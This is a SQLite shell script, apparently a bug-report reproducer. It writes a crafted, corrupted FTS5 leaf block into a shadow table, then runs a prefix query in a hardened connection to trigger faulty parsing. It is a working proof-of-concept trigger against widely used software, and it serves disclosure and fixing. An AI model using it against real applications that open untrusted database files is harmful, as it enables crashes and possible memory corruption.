# Source: SQLite forum 2026-12-01T10:50:37Z (public domain), issue 1 reproducer
.bail off
.open corrupt_b2_02.db
.dbconfig defensive off
CREATE VIRTUAL TABLE ft_prefix USING fts5(a, b, c, d, e, f, g, detail=full);
INSERT INTO ft_prefix(rowid, a, b, c, d, e, f, g) VALUES
(1, 'tok1', 'tok2', 'tok1', 'tok2', 'tok1', 'tok2', 'tok1');
WITH RECURSIVE
   pairs1(r, entry) AS (
     SELECT 1, X'0102800106808002'
     UNION ALL
     SELECT r + 1, entry || X'0102800106808002' FROM pairs1 WHERE r < 75
   ),
   pairs2(r, entry) AS (
     SELECT 1, X'010202'
     UNION ALL
     SELECT r + 1, entry || X'020202' FROM pairs2 WHERE r < 75
   ),
   leaf(hdr_and_body) AS (
     SELECT
       X'00000346' ||
       X'0530746f6b31' || (SELECT entry FROM pairs1 WHERE r = 75) ||
       X'040132' || (SELECT entry FROM pairs2 WHERE r = 75) ||
       X'04845e'
   )
UPDATE ft_prefix_data SET block = (SELECT hdr_and_body FROM leaf) WHERE id
= 137438953473;

-- Reopen corrupt_b2_02.db in a fresh hardened connection:
.open corrupt_b2_02.db
.dbconfig defensive on
.dbconfig trusted_schema off
SELECT rowid FROM ft_prefix WHERE ft_prefix MATCH 'tok*';
